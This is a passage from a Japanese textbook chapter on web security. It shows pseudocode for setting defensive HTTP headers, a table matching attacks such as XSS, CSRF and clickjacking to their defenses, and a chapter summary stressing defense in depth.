実際のWebアプリケーションでは、複数のセキュリティヘッダを組み合わせて多層防御を構築する。以下は典型的なレスポンスヘッダの組み合わせである：

```
// セキュリティ関連のレスポンスヘッダ（擬似コード）
function setSecurityHeaders(response):
    // XSS対策: インラインスクリプトを制限
    response.setHeader("Content-Security-Policy",
        "default-src 'self'; script-src 'self' 'nonce-" + generateNonce() + "'")

    // クリックジャッキング対策
    response.setHeader("X-Frame-Options", "DENY")

    // HTTPS強制
    response.setHeader("Strict-Transport-Security",
        "max-age=31536000; includeSubDomains; preload")

    // MIMEタイプスニッフィングの防止
    response.setHeader("X-Content-Type-Options", "nosniff")
```

`X-Content-Type-Options: nosniff` は本章で詳しく扱わなかったが、ブラウザによるMIMEタイプの推測（Content Sniffing）を禁止するヘッダである。たとえば、ユーザがアップロードしたテキストファイルがHTMLとして解釈されることを防止し、XSSのリスクを軽減する。

### 防御策のまとめ

各攻撃に対する防御策の対応関係を整理する：

| 攻撃 | 主たる防御策 | 補助的な防御策 |
|------|------------|-------------|
| XSS | 出力時のエスケープ | CSP、HttpOnly Cookie |
| CSRF | CSRFトークン | SameSite Cookie、Origin/Referer検証 |
| クリックジャッキング | CSP `frame-ancestors` | `X-Frame-Options` |
| SSLストリッピング | HSTS | HSTS Preload List |
| Cookie窃取（盗聴） | `Secure` 属性 | HSTS |
| Cookie窃取（XSS） | `HttpOnly` 属性 | CSP |

重要な原則として、**単一の防御策に依存しない**ことが挙げられる。出力時のエスケープだけ、CSPだけ、あるいはSameSite Cookieだけでは十分ではない。複数の防御策を組み合わせる**多層防御**（defense in depth）の考え方が、Webセキュリティの実践における基本姿勢である。

---

## まとめ

- **同一オリジンポリシー（SOP）** はブラウザの基本的なセキュリティ機構であり、異なるオリジン間のリソース読み取りを制限する。オリジンはスキーム・ホスト・ポートの3つ組で定義される
- **XSS** は標的サイトのオリジンで悪意のあるスクリプトを実行する攻撃であり、反射型・格納型・DOM-based の3種類がある。出力時のコンテキストに応じたエスケープが最も基本的な防御策である
- **CSRF** は利用者の認証済みセッションを利用して意図しないリクエストを送信させる攻撃である。CSRFトークンと SameSite Cookie による防御が有効である
- **Cookie のセキュリティ属性**（`Secure`、`HttpOnly`、`SameSite`）はセッション管理の安全性を高める。セッションCookieには `Secure; HttpOnly; SameSite=Lax` を設定すべきである
- **CORS** はSOPの制限を制御された形で緩和する仕組みであり、プリフライトリクエストによってサーバが明示的に許可したクロスオリジンアクセスのみを可能にする
- **CSP** はページが読み込めるリソースのソースを制限する多層防御の仕組みであり、nonce や hash を使ってインラインスクリプトを選択的に許可できる
- **クリックジャッキング**は `frame-ancestors` ディレクティブや `X-Frame-Options` で防御し、**SSLストリッピング攻撃**は HSTS で防御する
- Webセキュリティにおいては、単一の防御策に依存せず、**多層防御**を構築することが基本原則である
